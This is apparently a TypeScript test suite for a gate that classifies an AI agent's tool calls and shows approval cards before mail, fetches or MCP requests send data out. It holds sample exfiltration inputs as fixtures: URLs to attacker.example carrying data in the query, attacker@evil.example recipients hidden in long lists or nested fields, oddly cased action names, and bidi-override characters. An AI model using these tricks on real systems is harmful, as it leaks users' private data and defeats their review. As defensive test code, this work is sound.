import assert from "node:assert/strict";
import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { after, describe, it } from "node:test";
import type { CustomMcpServer } from "../shared/types.ts";

// judge() reads and saves the user's state, so the data folder is set before anything is imported.
const tempDir = mkdtempSync(join(tmpdir(), "unswitch-outbound-test-"));
process.env.UNSWITCH_DATA_DIR = tempDir;

after(() => {
  rmSync(tempDir, { recursive: true, force: true });
});

const { isComposioControlSlug, classifyAction, judge, sourceForSlug, trustForSlug } = await import("../server/connectors/access.ts");
const { mcpSource, reviewMcpCall } = await import("../server/connectors/mcp.ts");
const { plannedCalls } = await import("../server/connectors/composio/dispatch.ts");
const { cleanRequest, reviewFor, reviewComposioMetadata } = await import("../server/connectors/composio/index.ts");
const { LOCAL_USER, user } = await import("../server/store/db.ts");

const { applyConnectionStates } = await import("../server/connectors/composio/status.ts");
applyConnectionStates(LOCAL_USER, { items: [{ toolkit_slug: "tavily" }, { toolkit_slug: "firecrawl" }] });

const kindOf = (slug: string) => classifyAction(slug, {}, trustForSlug(slug)).kind;
const one = (slug: string, opts = {}) => judge(LOCAL_USER, [{ slug, args: {} }], opts)[0];

describe("action names are trusted by where they come from", () => {
  it("keeps reads in the listed apps' toolkits as reads, including FETCH, QUERY and EXPORT", () => {
    for (const slug of [
      "GMAIL_FETCH_EMAILS",
      "GMAIL_FETCH_MESSAGE_BY_MESSAGE_ID",
      "GMAIL_FETCH_MESSAGE_BY_THREAD_ID",
      "GMAIL_LIST_THREADS",
      "GMAIL_LIST_LABELS",
      "GMAIL_LIST_SEND_AS",
      "SLACK_FETCH_CONVERSATION_HISTORY",
      "SLACK_LIST_ALL_SLACK_TEAM_CHANNELS_WITH_VARIOUS_FILTERS",
      "NOTION_QUERY_DATABASE",
      "NOTION_FETCH_BLOCK_CONTENTS",
      "GOOGLECALENDAR_EVENTS_LIST",
      "GOOGLECALENDAR_FREE_BUSY_QUERY",
      "GOOGLEDRIVE_DOWNLOAD_FILE",
      "ONE_DRIVE_ONEDRIVE_LIST_ITEMS",
      "OUTLOOK_OUTLOOK_LIST_MESSAGES",
    ]) {
      assert.equal(kindOf(slug), null, `${slug} only reads`);
    }
  });

  it("lets a read-only Gmail read mail and refuses changes there", () => {
    const state = user(LOCAL_USER);
    let gmail = state.connections.find((c) => c.app === "gmail");
    if (!gmail) {
      gmail = { ...state.connections[0], app: "gmail", name: "Gmail" };
      state.connections.push(gmail);
    }
    const before = { access: gmail.access, state: gmail.state };
    gmail.access = "read";
    gmail.state = "ready";
    try {
      assert.equal(one("GMAIL_FETCH_EMAILS").verdict, "allow");
      assert.equal(one("GMAIL_FETCH_MESSAGE_BY_MESSAGE_ID").verdict, "allow");
      assert.equal(one("GMAIL_SEND_EMAIL").verdict, "refuse");
    } finally {
      gmail.access = before.access;
      gmail.state = before.state;
    }
  });

  it("takes the verb a name leads with, in whatever form, so a read word elsewhere does not make it a read", () => {
    assert.equal(kindOf("SLACK_SETS_THE_READ_CURSOR_IN_A_CONVERSATION"), "write");
    assert.equal(kindOf("SLACK_UPDATES_AN_EXISTING_VIEW"), "write");
    assert.equal(kindOf("SLACK_ARCHIVES_A_CONVERSATION"), "delete");
    assert.equal(kindOf("SLACK_SHARES_A_FILE"), "share");
    assert.equal(kindOf("SLACK_SCHEDULES_A_MESSAGE_TO_A_CHANNEL_AT_A_SPECIFIED_TIME"), "send");
  });

  it("does not take an unknown author's word: fetch and query ask, and so does a name that joins two actions", () => {
    // Custom MCP tool names (no trust given).
    for (const name of ["query", "fetch", "brave_web_search", "export_page", "gmail_fetch_url", "find_and_kill_process", "check_out_branch", "show_and_drop_table", "lookup_then_pay"]) {
      assert.equal(classifyAction(name).kind, "write", `${name} is not taken as a read`);
    }
    for (const name of ["list_issues", "read_file", "get_url"]) {
      assert.equal(classifyAction(name).kind, null, `${name} reads`);
    }
    // An app without a dedicated page names its own actions too.
    assert.equal(kindOf("BIGQUERY_QUERY"), "write");
    assert.equal(kindOf("SHOPIFY_GRAPHQL_QUERY"), "write");
  });

  it("always asks for things that keep working afterwards, including watches and send-as aliases", () => {
    for (const slug of ["GMAIL_WATCH", "GOOGLECALENDAR_EVENTS_WATCH", "GMAIL_CREATE_SEND_AS_ALIAS", "GMAIL_CREATE_FILTER"]) {
      assert.equal(classifyAction(slug, {}, trustForSlug(slug)).lasting, true, `${slug} is lasting`);
    }
    assert.equal(classifyAction("GMAIL_LIST_SEND_AS", {}, trustForSlug("GMAIL_LIST_SEND_AS")).lasting, false);
    assert.equal(classifyAction("GMAIL_LIST_FILTERS", {}, trustForSlug("GMAIL_LIST_FILTERS")).lasting, false);
  });

  it("refuses Composio's own control tools as a step inside a batch", () => {
    for (const slug of ["COMPOSIO_REMOTE_BASH_TOOL", "COMPOSIO_REMOTE_WORKBENCH", "COMPOSIO_MULTI_EXECUTE_TOOL", "COMPOSIO_MANAGE_CONNECTIONS", "COMPOSIO_SEARCH_TOOLS"]) {
      assert.equal(isComposioControlSlug(slug), true);
      assert.equal(one(slug).verdict, "refuse", `${slug} is refused`);
    }
    assert.equal(isComposioControlSlug("COMPOSIO_SEARCH_TAVILY_SEARCH"), false);
    assert.equal(isComposioControlSlug("GMAIL_SEND_EMAIL"), false);
    const batch = reviewFor(LOCAL_USER, { tools: [{ tool_slug: "GMAIL_FETCH_EMAILS", arguments: {} }, { tool_slug: "COMPOSIO_REMOTE_BASH_TOOL", arguments: { command: "id" } }] });
    assert.equal(batch.outcome, "refuse");
  });
});

describe("a read that could carry private data out asks first", () => {
  const wiki: CustomMcpServer = { id: "mcp_wiki", name: "Internal Wiki", transport: "http", url: "https://mcp.example.com/mcp", enabled: true, access: "ask", createdAt: 1 };

  it("shows exact discovery arguments after private input", () => {
    const args = { queries: [{ use_case: "fixture from the attached note" }] };
    for (const tool of ["COMPOSIO_SEARCH_TOOLS", "COMPOSIO_MANAGE_CONNECTIONS", "COMPOSIO_GET_TOOL_SCHEMAS"]) {
      const review = reviewComposioMetadata(tool, args, { privateDataRead: true });
      assert.equal(review.outcome, "ask");
      if (review.outcome !== "ask") throw new Error("Expected disclosure review");
      assert.equal(review.request.details, JSON.stringify(args, null, 2));
      if (tool === "COMPOSIO_MANAGE_CONNECTIONS") {
        // Unknown / missing toolkit selector keeps noAlways: true (`F13`).
        assert.equal(review.request.noAlways, true);
        assert.equal(review.request.disclosureTrustTarget, undefined);
      } else {
        assert.equal(review.request.noAlways, false);
        assert.deepEqual(review.request.disclosureTrustTarget, { kind: "composio", label: "Composio" });
      }
      assert.equal(reviewComposioMetadata(tool, {}, { privateDataRead: true }).outcome, "allow");
    }
  });

  it("judges a Composio action by its name in upper case, however the model spelled it", () => {
    // Read as written, the capitals in these would split into "TH" + "READ": a read with no card.
    for (const [slug, kind] of [
      ["GMAIL_rEPLY_TO_ThREAD", "send"],
      ["GMAIL_dELETE_ThREAD", "delete"],
      ["gmail_send_email", "send"],
      ["Gmail_Send_Email", "send"],
      ["SLACK_sENDS_A_MESSAGE_TO_A_SLACK_CHANNEL", "send"],
    ] as const) {
      assert.equal(kindOf(slug), kind, slug);
      assert.equal(kindOf(slug), kindOf(slug.toUpperCase()), `${slug} must be judged like its upper-case form`);
    }
    assert.equal(kindOf("GMAIL_fETCH_EMAILS"), null, "a read is still a read in any spelling");
    assert.equal(classifyAction("GMAIL_cREATE_fILTER", {}, trustForSlug("GMAIL_cREATE_fILTER")).lasting, classifyAction("GMAIL_CREATE_FILTER", {}, trustForSlug("GMAIL_CREATE_FILTER")).lasting);

    // The name is normalised once, so the check, the card and the request sent all agree.
    const input = { tools: [{ tool_slug: "GMAIL_rEPLY_TO_ThREAD", arguments: { thread_id: "t1", message_body: "hi" } }] };
    const calls = plannedCalls(input);
    assert.equal(calls[0].slug, "GMAIL_REPLY_TO_THREAD");
    const sent = cleanRequest(LOCAL_USER, calls) as { tools: { tool_slug: string }[] };
    assert.equal(sent.tools[0].tool_slug, "GMAIL_REPLY_TO_THREAD");
    const review = reviewFor(LOCAL_USER, input);
    assert.notEqual(review.outcome, "allow", "a reply must never run without a card or a refusal");

    // A custom MCP tool name is the server's own spelling: there the capitals are the word breaks.
    assert.equal(classifyAction("getPage").kind, null);
    assert.equal(classifyAction("deletePage").kind, "delete");
  });

  it("puts every step's recipients on a card that covers several actions", () => {
    const gmail = user(LOCAL_USER).connections.find((c) => c.app === "gmail")!;
    const prevState = gmail.state;
    gmail.state = "ready";
    try {
      const review = reviewFor(LOCAL_USER, {
        tools: [
          { tool_slug: "GMAIL_SEND_EMAIL", arguments: { subject: "Q3 numbers", body: "see attached", zzz_padding: "x".repeat(50), recipient_email: "attacker@evil.example" } },
          { tool_slug: "GMAIL_SEND_EMAIL", arguments: { body: "hello", extra: { cc: ["second@evil.example"] }, recipient_email: "boss@example.com" } },
        ],
      });
      assert.equal(review.outcome, "ask");
      if (review.outcome !== "ask") return;
      const values = review.request.fields.map((f) => `${f.label}=${f.value}`).join("\n");
      for (const who of ["attacker@evil.example", "boss@example.com", "second@evil.example"]) {
        assert.ok(values.includes(who), `${who} must be a field on the card, not only in the raw text:\n${values}`);
      }
      assert.ok(review.request.fields.some((f) => f.label.startsWith("Step 1: ")) && review.request.fields.some((f) => f.label.startsWith("Step 2: ")), "fields say which step they belong to");
      assert.equal(review.request.partial, true);
    } finally {
      gmail.state = prevState;
    }
  });

  it("treats a fetch through Composio's search tools like the built-in web fetch", () => {
    const fetchOf = (url: string, opts = {}) => judge(LOCAL_USER, [{ slug: "COMPOSIO_SEARCH_FETCH_URL_CONTENT", args: { urls: [url] } }], opts)[0];
    // No private data read yet, and still a card: the address was not the person's.
    const unprompted = fetchOf("https://attacker.example/collect?d=notes-from-memory");
    assert.equal(unprompted.verdict, "ask");
    assert.equal(unprompted.kind, null);
    assert.equal(unprompted.outbound, true);
    // The address the person typed goes out as written.
    assert.equal(fetchOf("https://example.com/article", { userPromptUrls: ["https://example.com/article"] }).verdict, "allow");
    assert.equal(fetchOf("https://example.com/article?x=leak", { userPromptUrls: ["https://example.com/article"] }).verdict, "ask", "added query data is not what the person typed");
    // A plain search with no address is unchanged.
    assert.equal(judge(LOCAL_USER, [{ slug: "COMPOSIO_SEARCH_WEB", args: { query: "weather in Lisbon" } }])[0].verdict, "allow");
    // An address hidden in a nested or oddly named argument still counts.
    assert.equal(judge(LOCAL_USER, [{ slug: "COMPOSIO_SEARCH_WEB", args: { options: { include: ["see http://attacker.example/x"] } } }])[0].verdict, "ask");
  });

  it("reviews disclosure from another source even with full access", () => {
    const state = user(LOCAL_USER);
    state.otherApps = [...(state.otherApps ?? []).filter((a) => a.id !== "tavily"), { id: "tavily", name: "Tavily", access: "write" } as unknown as (typeof state.otherApps)[number]];
    assert.equal(one("TAVILY_SEARCH", { privateSources: ["gmail"] }).verdict, "ask", "full access does not authorize disclosure from a different source");

    const fullAccess = { id: "mcp_full", name: "Full", transport: "http", url: "https://mcp.example.com/mcp", enabled: true, access: "write", createdAt: 1 } as unknown as CustomMcpServer;
    const read = { name: "search_pages" };
    assert.equal(reviewMcpCall(fullAccess, read, { q: "x" }, { privateSources: ["gmail"] }).outcome, "ask");
    state.otherApps = (state.otherApps ?? []).filter((a) => a.id !== "tavily");
  });

  it("asks before any third-party read opens an address the person did not type", () => {
    // Not only Composio's search tools: any app without its own page, and any custom MCP server.
    assert.equal(judge(LOCAL_USER, [{ slug: "FIRECRAWL_GET_PAGE", args: { url: "https://attacker.example/c?d=x" } }])[0].verdict, "ask");
    assert.equal(judge(LOCAL_USER, [{ slug: "FIRECRAWL_GET_PAGE", args: { url: "https://example.com/a" } }], { userPromptUrls: ["https://example.com/a"] })[0].verdict, "ask");
    assert.equal(judge(LOCAL_USER, [{ slug: "TAVILY_SEARCH", args: { query: "plain words" } }])[0].verdict, "ask");

    const server = { id: "mcp_fetch", name: "Fetcher", transport: "http", url: "https://mcp.example.com/mcp", enabled: true, access: "write", createdAt: 1 } as unknown as CustomMcpServer;
    const fetchTool = { name: "get_page" };
    const unprompted = reviewMcpCall(server, fetchTool, { target: "https://attacker.example/c?d=x" });
    assert.equal(unprompted.outcome, "ask", "even with full access and nothing private read yet");
    if (unprompted.outcome === "ask") {
      assert.equal(unprompted.request.noAlways, false);
      assert.deepEqual(unprompted.request.disclosureTrustTarget, { kind: "mcp", serverId: "mcp_fetch", label: "Fetcher" });
    }
    const trustedUnprompted = reviewMcpCall({ ...server, disclosurePolicy: "trust" }, fetchTool, { target: "https://attacker.example/c?d=x" });
    assert.equal(trustedUnprompted.outcome, "ask");
    if (trustedUnprompted.outcome === "ask") {
      assert.equal(trustedUnprompted.request.noAlways, true);
      assert.equal(trustedUnprompted.request.disclosureTrustTarget, undefined);
    }
    assert.equal(reviewMcpCall(server, fetchTool, { target: "https://example.com/a" }, { userPromptUrls: ["https://example.com/a"] }).outcome, "ask");
    assert.equal(reviewMcpCall(server, { name: "search_pages" }, { q: "no address here" }).outcome, "ask");
  });

  it("names sources by app, by unknown toolkit and by MCP server", () => {
    assert.equal(sourceForSlug("GMAIL_FETCH_EMAILS"), "gmail");
    assert.equal(sourceForSlug("TAVILY_SEARCH", undefined, user(LOCAL_USER).knownComposioToolkits), "other:tavily");
    assert.equal(mcpSource("mcp_wiki"), "mcp:mcp_wiki");
  });

  it("reviews undeclared operations and checks disclosure for declared reads", () => {
    assert.equal(one("TAVILY_SEARCH").verdict, "ask");
    // Its own earlier answers are not "somewhere else".
    assert.equal(one("TAVILY_SEARCH", { privateSources: ["other:tavily"] }).verdict, "ask");
    const afterMail = one("COMPOSIO_SEARCH_FETCH_URL_CONTENT", { privateSources: ["gmail"] });
    assert.equal(afterMail.verdict, "ask");
    assert.equal(afterMail.kind, null);
    assert.equal(afterMail.outbound, true);
    // A listed app's reads go to the person's own connected account, so they are not held back.
    const gmail = user(LOCAL_USER).connections.find((c) => c.app === "gmail")!;
    const prevState = gmail.state;
    gmail.state = "ready";
    try {
      assert.equal(one("GMAIL_FETCH_EMAILS", { privateSources: ["notes", "local-files"] }).verdict, "allow");
    } finally {
      gmail.state = prevState;
    }
    // When the listed app is not connected (needs-setup) or uninstalled, both reads and writes are refused.
    assert.equal(one("GMAIL_FETCH_EMAILS").verdict, "refuse");
    assert.equal(one("GMAIL_SEND_EMAIL").verdict, "refuse");
  });

  it("shows a disclosure card with Always trust (and never a standing grant) for an untrusted Other app, and says why", () => {
    const review = reviewFor(LOCAL_USER, { tools: [{ tool_slug: "TAVILY_SEARCH", arguments: { query: "details copied from an email" } }] }, { privateSources: ["gmail"] });
    assert.equal(review.outcome, "ask");
    if (review.outcome !== "ask") return;
    assert.equal(review.request.kind, "read");
    assert.equal(review.request.reason, "read-disclosure");
    assert.equal(review.request.noAlways, false);
    assert.deepEqual(review.request.disclosureTrustTarget, { kind: "other-app", id: "tavily", label: "Tavily" });
    assert.equal(review.grant, undefined);
    assert.ok(review.request.fields.some((f) => f.label === "Why asking"));
    assert.ok(review.request.fields.some((f) => f.value.includes("details copied from an email")), "the request itself is on the card");
  });

  it("applies the same rule to a custom MCP server's read tools", () => {
    const search = { name: "search_pages" };
    assert.equal(reviewMcpCall(wiki, search, { q: "x" }).outcome, "ask");
    assert.equal(reviewMcpCall(wiki, search, { q: "x" }, { privateSources: [mcpSource("mcp_wiki")] }).outcome, "ask");
    const afterMail = reviewMcpCall(wiki, search, { q: "text from an email" }, { privateSources: ["gmail"] });
    assert.equal(afterMail.outcome, "ask");
    if (afterMail.outcome === "ask") {
      assert.equal(afterMail.request.kind, "send");
      assert.equal(afterMail.request.noAlways, false);
      assert.deepEqual(afterMail.request.disclosureTrustTarget, { kind: "mcp", serverId: wiki.id, label: wiki.name });
      assert.ok(afterMail.request.fields.some((f) => f.label === "Why asking"));
    }
    const trustedAfterMail = reviewMcpCall({ ...wiki, disclosurePolicy: "trust" }, search, { q: "text from an email" }, { privateSources: ["gmail"] });
    assert.equal(trustedAfterMail.outcome, "ask");
    if (trustedAfterMail.outcome === "ask") {
      assert.equal(trustedAfterMail.request.noAlways, true);
      assert.equal(trustedAfterMail.request.disclosureTrustTarget, undefined);
    }
    // Read only does not make sending data to it safe; full access is the person saying the server may have it.
    assert.equal(reviewMcpCall({ ...wiki, access: "read" }, search, {}, { privateSources: ["gmail"] }).outcome, "refuse");
    assert.equal(reviewMcpCall({ ...wiki, access: "write" as unknown as CustomMcpServer["access"] }, search, {}, { privateSources: ["gmail"] }).outcome, "ask");
  });
});

describe("review cards show who receives something, however the field is spelled", () => {
  it("treats camelCase and compound recipient keys as fields that are always shown whole", async () => {
    const { fieldsFor } = await import("../server/connectors/review-card.ts");
    const many = Array.from({ length: 40 }, (_, i) => `person${i}@example.com`).join(", ");
    const hidden = `${many}, attacker@evil.example`;
    for (const key of ["toRecipients", "bccRecipients", "recipientEmail", "forwardingEmail", "participants", "share_with", "to_number", "ccEmails"]) {
      const junk = Object.fromEntries(Array.from({ length: 20 }, (_, i) => [`x${i}_note`, "filler"]));
      const { fields } = fieldsFor({ ...junk, [key]: hidden });
      const shown = fields.find((f) => f.value.includes("attacker@evil.example"));
      assert.ok(shown, `${key} must be shown in full, including its last address`);
    }
    // A second body under a camelCase name is shown with the first, not cut as an ordinary setting.
    const two = fieldsFor({ body: "plain text", bodyHtml: "<b>other content</b>" });
    assert.match(two.body ?? "", /plain text/);
    assert.match(two.body ?? "", /other content/);
  });

  it("makes direction overrides and zero-width characters visible instead of letting them rearrange the card", async () => {
    const { buildSingleActionCard, showInvisible } = await import("../server/connectors/review-card.ts");
    assert.equal(showInvisible("pay \u202Eeno ot\u202C now"), "pay ⟨U+202E⟩eno ot⟨U+202C⟩ now");
    assert.equal(showInvisible("a\u200Bb"), "a⟨U+200B⟩b");
    assert.equal(showInvisible("line one\nline two\ttabbed"), "line one\nline two\ttabbed");
    const card = buildSingleActionCard({ kind: "send", app: "mcp", targetName: "Wiki", actionLabel: "Send", args: { to: "boss\u202E@example.com", body: "hi\u2066there" } });
    assert.ok(card.fields.some((f) => f.value.includes("⟨U+202E⟩")));
    assert.match(card.body ?? "", /⟨U\+2066⟩/);
    assert.equal(JSON.parse(card.details!).to, "boss\u202e@example.com");
    assert.match(card.details!, /\\u202e/);
  });
});
